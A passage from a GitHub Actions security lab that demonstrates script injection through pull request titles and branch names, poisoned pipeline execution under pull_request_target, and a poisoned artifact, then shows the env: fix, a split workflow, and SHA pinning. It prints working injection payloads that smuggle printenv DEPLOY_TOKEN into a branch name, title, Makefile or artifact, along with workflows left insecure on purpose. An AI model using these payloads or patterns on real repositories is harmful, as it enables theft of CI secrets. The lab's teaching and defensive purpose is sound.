cat "$PWN/branch.txt"
```

<!-- gate: output -->

```text
lab-fake-deploy-token

CHECK ok: the branch name is a valid ref and its injection wrote the job secret
```

The pull request author sets the branch name, and the workflow does not review
it. Git's check passes, so the name looks like a plain word and is not one.

**Step 6: the fix, each value through env:.** The value moves into an `env:`
entry, and the `run:` line reads it as a quoted shell variable. GitHub's
[secure use guide][secure-use] describes this pattern as an intermediate
environment variable that "doesn't interact with the script generation process".

```bash
diff -u .github/workflows/triage.yml .github/workflows/triage-fixed.yml | tail -n +3 | grep -E '^[-+]' | grep -v -E '^(\+\+\+|---)'
```

<!-- gate: output -->

```text
-name: triage
+name: triage-fixed
-        run: echo "Triaging ${{ github.event.pull_request.title }}"
+        env:
+          PR_TITLE: ${{ github.event.pull_request.title }}
+        run: echo "Triaging $PR_TITLE"
-        run: echo "Branch ${{ github.head_ref }}"
+        env:
+          HEAD_REF: ${{ github.head_ref }}
+        run: echo "Branch $HEAD_REF"
```

There are two `env:` blocks, one per untrusted value. The `${{ }}` expression
now sits only in `env:`, and no `run:` text contains it. The lab runs both
linters on the fixed file.

```bash
actionlint -shellcheck= -pyflakes= .github/workflows/triage-fixed.yml; echo "actionlint exit=$?"
```

<!-- gate: output -->

```text
actionlint exit=0
```

```bash
zizmor --offline --no-progress --color never --format plain .github/workflows/triage-fixed.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
```

<!-- gate: output -->

```text
No findings to report. Good job! (3 suppressed)
```

zizmor reports nothing, but it still counts 3 suppressed findings. Those are
hidden by the default persona, and the fix did not change that count. Read
them with `--persona=auditor`, as the [zizmor usage guide][zizmor-usage]
describes.

Both attacks now run against the fixed workflow. The title event first.

```bash
act pull_request -W .github/workflows/triage-fixed.yml -e event-title.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[triage-fixed/triage] ⭐ Run Set up job
[triage-fixed/triage]   ✅  Success - Set up job
[triage-fixed/triage] ⭐ Run Main Greet the author
[triage-fixed/triage]   | Triaging fix typo"; printenv DEPLOY_TOKEN > "$PWN/title.txt"; echo "
[triage-fixed/triage]   ✅  Success - Main Greet the author [3.133508ms]
[triage-fixed/triage] ⭐ Run Main Name the branch
[triage-fixed/triage]   | Branch docs/readme
[triage-fixed/triage]   ✅  Success - Main Name the branch [2.624015ms]
[triage-fixed/triage] ⭐ Run Complete job
[triage-fixed/triage] Cleaning up container for job triage
[triage-fixed/triage]   ✅  Success - Complete job
[triage-fixed/triage] 🏁  Job succeeded
```

The title prints as literal text. Its quote and semicolon are characters in the
message, and no command runs. Next is the branch event.

```bash
act pull_request -W .github/workflows/triage-fixed.yml -e event-branch.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[triage-fixed/triage] ⭐ Run Set up job
[triage-fixed/triage]   ✅  Success - Set up job
[triage-fixed/triage] ⭐ Run Main Greet the author
[triage-fixed/triage]   | Triaging Fix typo in README
[triage-fixed/triage]   ✅  Success - Main Greet the author [2.966113ms]
[triage-fixed/triage] ⭐ Run Main Name the branch
[triage-fixed/triage]   | Branch x";printenv${IFS}DEPLOY_TOKEN>"$PWN/branch.txt";echo${IFS}"y
[triage-fixed/triage]   ✅  Success - Main Name the branch [2.581275ms]
[triage-fixed/triage] ⭐ Run Complete job
[triage-fixed/triage] Cleaning up container for job triage
[triage-fixed/triage]   ✅  Success - Complete job
[triage-fixed/triage] 🏁  Job succeeded
```

The branch prints whole, with its quote, `${IFS}` and redirect as text. Last,
the lab counts the files in `$PWN`.

On macOS, BSD `wc` pads the count with leading spaces, so a macOS reader sees
`       0` where the transcript, from a Linux runner, shows `0`.

```bash
ls "$PWN" | wc -l
```

<!-- gate: output -->

```text
0

CHECK ok: with env: the same two events write nothing
CHECK ok: zizmor reports nothing on the fixed workflow
```

The count is zero. Neither exploit wrote its file.

Two limits apply. The fix works where the value enters the script, and a clean
linter result does not review the rest of the workflow, so every `run:` line
that reads an event value needs the same treatment. The lab's job also has a
secret only because act is given one with `-s`. On a real pull request from a
fork, GitHub does not pass secrets to the runner. The same file is dangerous
wherever its job does receive a secret, and the next part of the lab uses the
trigger that does.

The approval setting for workflows from forks is covered in [18.09](09-runners-and-repository-governance.md).

### Part 2: poisoned pipeline execution with pull_request_target, then the split

A pipeline runs code from the repository. OWASP calls the risk that an attacker
gets their own code run there [CICD-SEC-4, Poisoned Pipeline Execution][sec4].
It names three forms:

- **Direct PPE (D-PPE).** The attacker changes the pipeline's own
  configuration file, by pushing to an unprotected branch or by opening a pull
  request from a branch or a fork.
- **Indirect PPE (I-PPE).** The configuration file cannot be edited, so the
  attacker changes a file it uses instead: a Makefile, a test script or a
  linter config.
- **Public PPE (3PE).** Outside contributors' pull requests run unreviewed code
  in a public repository.

The OWASP page recommends running unreviewed code on isolated nodes without
secrets, and limiting or requiring approval for forks and outside
contributors.

The pipeline chapter, [15.02][r04], shows the vulnerable workflow shape in its
`pull_request_target` snippet, around lines 484 to 489. It is not repeated
here. This section runs the indirect form, because the file the attacker changes
is a Makefile. The direct and public forms are cited, not run.

#### The indirect case: one line of the Makefile

Step 7 is the change a fork's pull request makes. It is deliberate: it is the
attacker's edit. Its diff against the base branch is one added line:

```bash
git -C "$work/fork" diff main typo-fix | tail -n +5
```

<!-- gate: output -->

```text
@@ -1,2 +1,3 @@
 test:
    @echo "tests pass"
+   @printenv DEPLOY_TOKEN > "$$PWN/exfil.txt" || true
```

The `$$` is `make`'s escape for a shell variable, so the recipe writes the
token to `$PWN/exfil.txt`. The change reads like a harmless log line, which is
what makes an indirect attack hard to see in review.

#### Step 8: what the linters say

The workflow is `pr-build.yml`, and it is vulnerable on purpose. It runs on
`pull_request_target`, so it takes its file from the default branch. Its first
step checks out the pull request head, and its second step runs `make test`
with the deploy token in the environment. The checkout is written with `git`,
what `actions/checkout` does with `ref: github.event.pull_request.head.sha`,
so the lab needs no network.

```yaml
# INSECURE ON PURPOSE: pull_request_target runs fork code with secrets. Lab only.
name: pr-build
on:
  pull_request_target:
    types: [opened, synchronize]
permissions:
  contents: read
  pull-requests: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      # What actions/checkout does with ref: github.event.pull_request.head.sha,
      # written with git so the lab needs no network.
      - name: Check out the pull request head
        env:
          HEAD_REPO: ${{ github.event.pull_request.head.repo.clone_url }}
          HEAD_SHA: ${{ github.event.pull_request.head.sha }}
        run: |
          git clone --quiet "$HEAD_REPO" pr
          git -C pr checkout --quiet "$HEAD_SHA"
      - name: Test the change
        working-directory: pr
        env:
          DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
        run: make test
```

zizmor reads it without running it:

```bash
zizmor --offline --no-progress --color never --format plain .github/workflows/pr-build.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
```

<!-- gate: output -->

```text
error[dangerous-triggers]: use of fundamentally insecure workflow trigger
6 findings (5 suppressed): 0 informational, 0 low, 0 medium, 1 high
```

zizmor reports one high finding, on the trigger. Five more are suppressed by
its default persona. The zizmor usage page says `--persona=auditor` shows
suppressed findings ([zizmor usage][zizmor-usage]). The lab did not run that
persona, so those five are not described here.

#### Step 9: the pull request runs with the secret

This step is deliberate: it is the exploit. act runs the workflow as a
`pull_request_target` event with a fake deploy token as a secret. The checkout
is a `git clone` followed by `git checkout` of `head.sha`, the pull request's
head commit, so the fork's Makefile is the one that runs. Nothing in the file
says "run the pull request", and that is the trap.

```bash
act pull_request_target -W .github/workflows/pr-build.yml -e event-prt.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[pr-build/build] ⭐ Run Set up job
[pr-build/build]   ✅  Success - Set up job
[pr-build/build] ⭐ Run Main Check out the pull request head
[pr-build/build]   ✅  Success - Main Check out the pull request head [97.784064ms]
[pr-build/build] ⭐ Run Main Test the change
[pr-build/build]   | tests pass
[pr-build/build]   ✅  Success - Main Test the change [8.906796ms]
[pr-build/build] ⭐ Run Complete job
[pr-build/build] Cleaning up container for job build
[pr-build/build]   ✅  Success - Complete job
[pr-build/build] 🏁  Job succeeded
```

The file the recipe wrote holds the secret:

```bash
cat "$PWN/exfil.txt"
```

<!-- gate: output -->

```text
lab-fake-deploy-token
```

The script's check prints `CHECK ok: the pull request code read the base
repository secret under pull_request_target`.

On GitHub the line would not write a file. It would send the token over HTTPS
to a host the attacker picks. An egress control should stop that call. Part 5
of this lab shows block mode refusing one such call.

The token is the other half of the risk. The GitHub docs say a
`pull_request_target` run gets a read/write `GITHUB_TOKEN`, and the quoted text
is:

> When a workflow is triggered by the pull_request_target event, the
> GITHUB_TOKEN is granted read/write repository permission, even when it is
> triggered from a public fork.

([workflow syntax, permissions][wf-syntax-perms]) act cannot show that scope.
It ignores `job.permissions` ([act, not supported][act-unsupported]), so the lab
shows the secret reaching fork code, not the token's write scope.

#### Steps 10 and 11: the split

The fix is to stop running fork code in the workflow that holds the secret. The
first workflow runs fork code with no secret. The second holds the secret and
reads only what the first saved.

Step 10 is the first half, `ci.yml`. The same pull request runs under
`pull_request`. GitHub gives a fork's `pull_request` run a read-only token and
no secrets, which the lab cites and does not show. The lab has no fork rules,
so it simply passes no secret. The last step stands in for
`actions/upload-artifact`: it writes the pull request number to a directory
that the lab treats as the artifact.

```yaml
name: ci
on:
  pull_request:
    types: [opened, synchronize]
permissions: {}
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - name: Check out the pull request
        env:
          HEAD_REPO: ${{ github.event.pull_request.head.repo.clone_url }}
          HEAD_SHA: ${{ github.event.pull_request.head.sha }}
        run: |
          git clone --quiet "$HEAD_REPO" pr
          git -C pr checkout --quiet "$HEAD_SHA"
      - name: Test the change
        working-directory: pr
        run: make test
      # In a real run actions/upload-artifact uploads this directory.
      - name: Record the pull request number
        env:
          PR_NUMBER: ${{ github.event.number }}
        run: echo "$PR_NUMBER" > "$ARTIFACT_DIR/pr-number.txt"
```

```bash
act pull_request -W .github/workflows/ci.yml -e event-prt.json -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[ci/test] ⭐ Run Set up job
[ci/test]   ✅  Success - Set up job
[ci/test] ⭐ Run Main Check out the pull request
[ci/test]   ✅  Success - Main Check out the pull request [91.978849ms]
[ci/test] ⭐ Run Main Test the change
[ci/test]   | tests pass
[ci/test]   ✅  Success - Main Test the change [8.143731ms]
[ci/test] ⭐ Run Main Record the pull request number
[ci/test]   ✅  Success - Main Record the pull request number [2.631696ms]
[ci/test] ⭐ Run Complete job
[ci/test] Cleaning up container for job test
[ci/test]   ✅  Success - Complete job
[ci/test] 🏁  Job succeeded
```

The payload ran and found no secret. The file it would have written is empty:

```bash
wc -c < "$PWN/exfil.txt" | tr -d ' '
```

<!-- gate: output -->

```text
0
```

The same run saved the pull request number as an artifact:

```bash
cat "$ARTIFACT_DIR/pr-number.txt"
```

<!-- gate: output -->

```text
8
```

The script's check prints `CHECK ok: under pull_request the payload ran and
found no secret`.

Step 11 is the second half, `report.yml`. It runs on `workflow_run`, so it
starts after the first workflow ends. It is the only workflow with
`DEPLOY_TOKEN` in its environment, and its token scope is
`pull-requests: write` and nothing else. It reads the artifact, checks that it
is an integer, and comments. The lab places the artifact file itself, because
act does not download GitHub artifacts.

```yaml
name: report
on:
  workflow_run:
    workflows: [ci]
    types: [completed]
permissions: {}
jobs:
  comment:
    if: github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      # In a real run actions/download-artifact fills ARTIFACT_DIR from the run
      # in github.event.workflow_run.id.
      - name: Read the pull request number
        id: read
        run: |
          n=$(head -c 20 "$ARTIFACT_DIR/pr-number.txt")
          case "$n" in
            ''|*[!0-9]*) echo "rejected: the artifact is not a plain integer"; exit 1 ;;
          esac
          echo "pr=$n" >> "$GITHUB_OUTPUT"
      - name: Comment on the pull request
        env:
          PR: ${{ steps.read.outputs.pr }}
        run: echo "would comment on pull request $PR"
```

A real download needs one more permission than the lab's file shows. The
[download-artifact README][download-artifact] says the token used with a
`run-id` needs `actions: read` on the target repository, so the job on GitHub
would list `actions: read` beside `pull-requests: write`. The lab cannot show
that, because it never downloads anything.

```bash
act workflow_run -W .github/workflows/report.yml -e event-wr.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[report/comment] ⭐ Run Set up job
[report/comment]   ✅  Success - Set up job
[report/comment] ⭐ Run Main Read the pull request number
[report/comment]   ✅  Success - Main Read the pull request number [7.102966ms]
[report/comment]   ⚙  ::set-output:: pr=8
[report/comment] ⭐ Run Main Comment on the pull request
[report/comment]   | would comment on pull request 8
[report/comment]   ✅  Success - Main Comment on the pull request [3.923323ms]
[report/comment] ⭐ Run Complete job
[report/comment] Cleaning up container for job comment
[report/comment]   ✅  Success - Complete job
[report/comment] 🏁  Job succeeded
```

The privileged side reads one integer. The comment is a line that says what it
would do, because the lab has no GitHub to post to.

#### Steps 12 and 13: the artifact is untrusted input

Step 12 is deliberate: it is the attack on the second half. The pull request
writes a value that closes a quoted string and adds a command:

```bash
cat "$ARTIFACT_DIR/pr-number.txt"
```

<!-- gate: output -->

```text
8"; printenv DEPLOY_TOKEN > "$PWN/artifact.txt"; echo "
```

`report.yml` reads it:

```bash
act workflow_run -W .github/workflows/report.yml -e event-wr.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[report/comment] ⭐ Run Set up job
[report/comment]   ✅  Success - Set up job
[report/comment] ⭐ Run Main Read the pull request number
[report/comment]   | rejected: the artifact is not a plain integer
[report/comment]   ❌  Failure - Main Read the pull request number [7.283642ms]
[report/comment] exit status 1
[report/comment] ⭐ Run Complete job
[report/comment]   ✅  Success - Complete job
[report/comment] 🏁  Job failed
Error: Job 'comment' failed
```

Nothing was written:

```bash
ls "$PWN" | wc -l
```

<!-- gate: output -->

```text
0
```

The script's check prints `CHECK ok: the validating workflow rejected the
poisoned artifact and wrote nothing`.

Step 13 is deliberate: it is the exploit. The same artifact goes to
`report-naive.yml`, which is vulnerable on purpose. It writes the artifact's
value into a step output and then expands that output with `${{ }}` inside a
`run:` step.

```yaml
# INSECURE ON PURPOSE: an artifact's content inside a ${{ }} expression. Lab only.
name: report-naive
on:
  workflow_run:
    workflows: [ci]
    types: [completed]
permissions: {}
jobs:
  comment:
    if: github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      - name: Read the pull request number
        id: read
        run: echo "pr=$(cat "$ARTIFACT_DIR/pr-number.txt")" >> "$GITHUB_OUTPUT"
      - name: Comment on the pull request
        run: echo "would comment on pull request ${{ steps.read.outputs.pr }}"
```

First the linter:

```bash
zizmor --offline --no-progress --color never --format plain .github/workflows/report-naive.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
```

<!-- gate: output -->

```text
error[dangerous-triggers]: use of fundamentally insecure workflow trigger
info[template-injection]: code injection via template expansion
6 findings (4 suppressed, 1 unsafe fixes): 1 informational, 0 low, 0 medium, 1 high
```

zizmor reports the template injection at informational severity here, where
it reported high for the title and the branch name in step 2. The expression
is on a step output, not on an event field. The informational rating did not
make the leak any less real:

```bash
act workflow_run -W .github/workflows/report-naive.yml -e event-wr.json -s DEPLOY_TOKEN=lab-fake-deploy-token -P ubuntu-latest=-self-hosted --no-cache-server 2>&1 | grep -v -E '^(time=|level=)|^$'
```

<!-- gate: output -->

```text
[report-naive/comment] ⭐ Run Set up job
[report-naive/comment]   ✅  Success - Set up job
[report-naive/comment] ⭐ Run Main Read the pull request number
[report-naive/comment]   ✅  Success - Main Read the pull request number [7.283571ms]
[report-naive/comment]   ⚙  ::set-output:: pr=8"; printenv DEPLOY_TOKEN > "$PWN/artifact.txt"; echo "
[report-naive/comment] ⭐ Run Main Comment on the pull request
[report-naive/comment]   | would comment on pull request 8
[report-naive/comment]   | 
[report-naive/comment]   ✅  Success - Main Comment on the pull request [6.947999ms]
[report-naive/comment] ⭐ Run Complete job
[report-naive/comment] Cleaning up container for job comment
[report-naive/comment]   ✅  Success - Complete job
[report-naive/comment] 🏁  Job succeeded
```

```bash
cat "$PWN/artifact.txt"
```

<!-- gate: output -->

```text
lab-fake-deploy-token
```

The script's check prints `CHECK ok: the naive reader of the artifact leaked
the secret`. The fix is the one from step 6, together with the check from step
12. `report.yml` validates the value and then passes it through an intermediate
environment variable, quoted, so the artifact's text is data and not script.

#### Step 14: clean is not safe

Both halves pass actionlint, a syntax and type check for workflows:

```bash
actionlint -shellcheck= -pyflakes= .github/workflows/ci.yml .github/workflows/report.yml; echo "actionlint exit=$?"
```

<!-- gate: output -->

```text
actionlint exit=0
```

zizmor reads the same two files and still reports a finding:

```bash
zizmor --offline --no-progress --color never --format plain .github/workflows/ci.yml .github/workflows/report.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'
```

<!-- gate: output -->

```text
error[dangerous-triggers]: use of fundamentally insecure workflow trigger
7 findings (6 suppressed): 0 informational, 0 low, 0 medium, 1 high
```

A clean actionlint run means no syntax or type errors. It does not mean the
split is safe. zizmor still flags `dangerous-triggers`, and the lab does not
claim that finding is gone. Accept it the way [05.09][r03] records an
exception: write the reason and set an expiry date no more than 12 months out,
so that the decision is read again when the date passes.

#### What the lab substitutes for GitHub

- **No artifact download.** act does not fetch artifacts. The lab places
  `pr-number.txt` in `$ARTIFACT_DIR` itself.
- **Secrets by flag.** GitHub gives the workflow a stored secret. Here it is
  `-s DEPLOY_TOKEN=lab-fake-deploy-token`. The value is fake, and the lab
  prints it on purpose.
- **No fork rules.** act applies no read-only token for a fork's
  `pull_request`, withholds no secrets and runs no approval gate. Step 10 shows
  the no-secret outcome because the lab leaves the secret out.

### Part 3: a reusable workflow released as a version

A team that runs the same pipeline in many repositories keeps the pipeline in
one template repository. Each service calls it with a `uses:` line, and
whatever follows the `@` decides which code runs. The reference has the form
`{owner}/{repo}/{path}/{filename}@{ref}`
([reuse workflows][reuse]). A moving reference lets the template's owner change
that code without a pull request in the caller. The steps below compare three
ways of writing the same call.

The lab builds a template repository, `platform-team/pipeline-templates`, with
three tags. Tag `v1.0.0` is its first commit, and the moving tag `v1` points at
the same commit. Release `v1.0.0` declares two inputs, and one of them,
`skip-secret-scan`, lets a caller skip a job:

```yaml
name: pipeline
on:
  workflow_call:
    inputs:
      service:
        description: The service to build.
        type: string
        required: true
      skip-secret-scan:
        description: Skip the secret scan.
        type: boolean
        default: false
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    env:
      SERVICE: ${{ inputs.service }}
    steps:
      - run: echo "build $SERVICE"
  secret-scan:
    if: ${{ !inputs.skip-secret-scan }}
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - run: echo "scan for secrets"
```

The caller is one job that passes the override. Its `uses:` line is the part
that changes in step 15. This is the form pinned by commit SHA, with the
release in a comment. The branch form ends in `@main`, and the tag form in
`@v1`.

```yaml
name: ci
on: push
permissions: {}
jobs:
  pipeline:
    permissions:
      contents: read
    uses: platform-team/pipeline-templates/.github/workflows/pipeline.yml@1c24302cf50b64d456b00651d03bf4a77f7001f5 # v1.0.0
    with:
      service: catalog
      skip-secret-scan: true
```

#### Step 15: the same call by branch, by tag and by commit SHA

The three caller files, `by-branch.yml`, `by-tag.yml` and `by-sha.yml`, differ
only in the `@` reference. The lab prints each `uses:` line and runs zizmor on
each file.

```bash
for f in by-branch by-tag by-sha; do grep -h uses: .github/workflows/$f.yml | sed 's/^ *//'; zizmor --offline --no-progress --color never --format plain .github/workflows/$f.yml 2>&1 | grep -E '^(error|warning|info)\[|findings|No findings'; done
```

<!-- gate: output -->

```text
uses: platform-team/pipeline-templates/.github/workflows/pipeline.yml@main
error[unpinned-uses]: unpinned action reference
uses: platform-team/pipeline-templates/.github/workflows/pipeline.yml@v1
error[unpinned-uses]: unpinned action reference
uses: platform-team/pipeline-templates/.github/workflows/pipeline.yml@1c24302cf50b64d456b00651d03bf4a77f7001f5 # v1.0.0
No findings to report. Good job!
```

zizmor's `unpinned-uses` audit reports an error for the branch and for the
moving major tag. The full commit SHA, with the version in a comment, gets no
finding. A branch and a moving tag can both change under the caller without a
change to the caller's file.

GitHub's guidance on secure use says to pin an action to a full-length commit
SHA, verified to come from the action's own repository, and that "the same
principles apply to reusable workflows". Tags can be moved or deleted. Read
the [secure use reference][secure-use] before you choose a pin. The lab's
caller uses the SHA for that reason.

Immutable releases make the template side safer. A release with immutable
settings cannot have its tag or assets changed after it is published, the tag
cannot be deleted while the release exists, and an attestation is created. See
[immutable releases][immutable]. The template's release process should use
them. The caller still pins the SHA, because a SHA does not depend on any
setting of the template repository.

A workflow dependency lockfile does not cover this call. The `actions.lock`
file that the `gh actions-lock` extension creates pins actions, including
transitive ones. The [lockfile reference][lockfile] says reusable workflow
calls (`jobs.<job_id>.uses`) are not covered and are pinned by full commit
SHA. The `uses:` line is the only pin.

#### Step 16: the next release, and the bump

The template has a second release. `v2.0.0` removes the `skip-secret-scan`
input and the `if:` that read it, so the secret scan always runs. The lab
copies the pinned caller, points the copy at the `v2.0.0` commit with one
`sed` command, and shows the diff. `SHA2` holds the full commit SHA of
`v2.0.0` in the template repository.

```bash
cp .github/workflows/by-sha.yml bump.yml
sed -E "s|(pipeline.yml@)[0-9a-f]{40} # v[0-9.]+|\1$SHA2 # v2.0.0|" bump.yml > .github/workflows/by-sha.yml
diff -u bump.yml .github/workflows/by-sha.yml | tail -n +3 | grep -E '^[-+]' | sed -E 's/[0-9a-f]{40}/<40-hex commit>/'
```

<!-- gate: output -->

```text
-    uses: platform-team/pipeline-templates/.github/workflows/pipeline.yml@<40-hex commit> # v1.0.0
+    uses: platform-team/pipeline-templates/.github/workflows/pipeline.yml@<40-hex commit> # v2.0.0
```

<!-- gate: output -->

```text
CHECK ok: the bump moved the pin to the v2.0.0 commit
```

The diff changes one line. The version comment sits on the same line as the
SHA, so a reviewer sees both in one place. The last `sed` in the pipeline
replaces each commit with a placeholder, so the output shows the shape of the
change and not the hash.

A bot would normally open this pull request. Dependabot's `github-actions`
ecosystem is that bot, but the lab does not run it. The [supported ecosystems
page][dependabot] covers the GitHub repository syntax and the version comment
on a SHA pin. It does not say how Dependabot handles a SHA pin to a reusable
workflow in another repository. The lab does not assume that it would open
this pull request.

#### Steps 17 and 18: lint the bump before it merges

actionlint checks a call against the inputs the called workflow declares, but
it reads a called workflow only when that file is in the same repository, in
the `./path` form. The [actionlint checks reference][actionlint-checks]
describes the reusable workflow check. The lab therefore places the v2.0.0
file in the caller's tree at `.github/workflows/pipeline.yml`, which is the
path the message below names, and lints the caller against it. A real caller
pinned to `owner/repo/.github/workflows/pipeline.yml@<sha>` gets no such check
on its own: without the placed file, actionlint does not see the removed input.

Step 17 is a deliberate failure. The caller still passes the removed input.

```bash
actionlint -shellcheck= -pyflakes= .github/workflows/ci.yml 2>&1 | grep -E '^\.github'; echo "actionlint exit=${PIPESTATUS[0]}"
```

<!-- gate: output -->

```text
.github/workflows/ci.yml:11:7: input "skip-secret-scan" is not defined in "./.github/workflows/pipeline.yml" reusable workflow. defined input is "service" [workflow-call]
actionlint exit=1
```

<!-- gate: output -->

```text
CHECK ok: the bump is refused while the caller passes the removed input
```

Step 18 drops the override line from the caller and lints the same file again.

```bash
grep -v 'skip-secret-scan' .github/workflows/ci.yml > ci.yml && mv ci.yml .github/workflows/ci.yml
actionlint -shellcheck= -pyflakes= .github/workflows/ci.yml; echo "actionlint exit=$?"
```

<!-- gate: output -->

```text
actionlint exit=0
```

<!-- gate: output -->

```text
CHECK ok: without the override the bump lints clean
```

A release changes two things in a caller: the pin, and any input the release
removed. The lint checks both before the pull request merges, but only when
the called file is placed in the tree the way step 17 does it. Until the bump
merges, a caller that still pins v1.0.0 keeps running v1.0.0, so the failure
in step 17 stays on the pull request and does not reach a running pipeline.

#### Step 19: what a caller of this guide's own template may switch off

The guide's template, `.github/workflows/bookstore-pipeline.yml`, declares six
inputs. The lab reads the inputs, the jobs they gate and the two callers from
the file at the commit under test.

```bash
awk '/^    inputs:/{f=1;next} /^    outputs:/{f=0} f && /^      [a-z-]+:/{gsub(/[: ]/,""); print}' .github/workflows/bookstore-pipeline.yml | tr '\n' ' '; echo
```

<!-- gate: output -->

```text
service bookstore-dir publish dast repo-wide workflow-files 
```

```bash
awk '/^  [a-z-]+:$/ {job=$1} /^    if: .*inputs\./ {sub(/^ +/,""); print job, $0}' .github/workflows/bookstore-pipeline.yml
```

<!-- gate: output -->

```text
secrets: if: inputs.repo-wide
manifests: if: inputs.repo-wide
policy: if: inputs.repo-wide
workflow-hardening: if: inputs.repo-wide
dast: if: inputs.dast
```

`repo-wide: false` skips four jobs: secrets, manifests, policy and
workflow-hardening. `dast: false` skips the dast job. The `sign` job is the
one that decides whether an artifact is signed, so its condition decides what
a skipped job means:

```bash
grep -n 'contains(fromJSON.*needs\.' .github/workflows/bookstore-pipeline.yml
```

<!-- gate: output -->

```text
377:      && contains(fromJSON('["success", "skipped"]'), needs.secrets.result)
378:      && contains(fromJSON('["success", "skipped"]'), needs.manifests.result)
379:      && contains(fromJSON('["success", "skipped"]'), needs.policy.result)
380:      && contains(fromJSON('["success", "skipped"]'), needs.workflow-hardening.result)
381:      && contains(fromJSON('["success", "skipped"]'), needs.dast.result)
```

The five optional jobs must each succeed or be skipped. The other six jobs
that the condition names, build-test, sast, sca, image-lint, image-scan and
sbom, must succeed. So a switch that turns one of the five off does not block
signing: a caller that publishes with `repo-wide: false` and `dast: false`
turns five gates off and can still get a signature. The lab read the
condition's text and did not run it, and [07.03][r01] says it reads that path
and has not run it either. That is the reason the switches need a rule of their
own.

The two callers use the switches in these ways.

```bash
grep -n -E '^      (publish|dast|repo-wide):' .github/workflows/bookstore-pipeline-check.yml .github/workflows/bookstore-release.yml
```

<!-- gate: output -->

```text
.github/workflows/bookstore-pipeline-check.yml:60:      publish: false
.github/workflows/bookstore-pipeline-check.yml:63:      dast: ${{ matrix.service != 'payments-worker' }}
.github/workflows/bookstore-pipeline-check.yml:65:      repo-wide: ${{ matrix.service == 'catalog' }}
.github/workflows/bookstore-release.yml:114:      publish: true
.github/workflows/bookstore-release.yml:117:      dast: ${{ inputs.service != 'payments-worker' }}
.github/workflows/bookstore-release.yml:118:      repo-wide: true
```

```bash
awk '/^      workflow-files:/ {print FILENAME ": " NF - 1 " workflow files passed to zizmor"}' .github/workflows/bookstore-pipeline-check.yml .github/workflows/bookstore-release.yml
```

<!-- gate: output -->

```text
.github/workflows/bookstore-pipeline-check.yml: 4 workflow files passed to zizmor
.github/workflows/bookstore-release.yml: 4 workflow files passed to zizmor
```

The check workflow sets `repo-wide` only for the catalog leg of its matrix,
and turns `dast` off for payments-worker. The release workflow always sets
`repo-wide` to true. Both callers pass four workflow files to zizmor.

The table below is the rule set for a team that calls the template. The
"Today" column says what the repository does now. A row marked proposal is a
rule this chapter recommends, and the repository does not enforce it yet.

| Rule | What it covers | Today |
|---|---|---|
| Must stay fixed | The `sign` condition: build-test, sast, sca, image-lint, image-scan and sbom must succeed, and the five optional jobs must succeed or be skipped | In the repo today, lines 367 to 381 of the template. A proposal on top: a skipped optional job does not count as passing when `publish` is true |
| Must stay fixed | The permission ceiling: the token's permissions start at none, and each job adds only what it needs | In the repo today: line 59 sets `permissions: {}`. A called workflow's token can be reduced from the caller's, never raised (see the [reuse reference](https://docs.github.com/en/actions/how-tos/reuse-automations/reuse-workflows)) |
| Must stay fixed | Scanner pins, such as the zizmor version in `scan.sh` | In the repo today: `ci/scan.sh` pins zizmor by image digest |
| Must stay fixed | Fail-closed gates: a required gate that cannot run counts as a failure | Proposal as a written rule. The `sign` condition already fails when a required job fails |
| May be a parameter | `service`, `bookstore-dir`, `publish` | In the repo today, inputs at lines 30, 34 and 38 |
| Must be an exception with an owner and a date | Any switch that turns a gate off: `repo-wide` and `dast` | The switches exist today. The owner and date rule is a proposal: the template has no field for either |

The last row is the one most teams miss. A caller can switch a gate off in one
line, and the template keeps no record of who did it or until when. An
exception with an owner and an expiry date puts that decision in a place a
reviewer can read and a check can expire. Part 05
[supply chain chapter](../05-security/03-supply-chain.md) covers the signing
and scanning controls that these switches can turn off.

### Part 4: an inventory of triggers and credentials

Two questions come first. The first is which events can start a workflow that
reaches secrets. The second is which
credentials a workflow can reach, and whether any of them is stored and
long-lived. The OWASP CI/CD Top 10 speaks to the second one twice.
[CICD-SEC-2][sec2] asks you to map every identity and the permissions it uses,
then remove what is unused. [CICD-SEC-6][sec6] asks you to prefer temporary
credentials and rotate the static ones that remain.

The lab answers the first question with a check on triggers, and the second
with an inventory script that the lab writes into its work directory. `$work`
is that directory.

#### Step 20: the triggers of this repository's workflows

```bash
for f in .github/workflows/*.yml; do printf '%s: ' "$(basename "$f")"; awk '/^on:/{o=1;next} o&&/^[a-z]/{exit} o&&/^  [a-z_]+:/{gsub(/[:{} ]/,"");printf "%s ",$0}' "$f"; echo; done
```

<!-- gate: output -->

```text
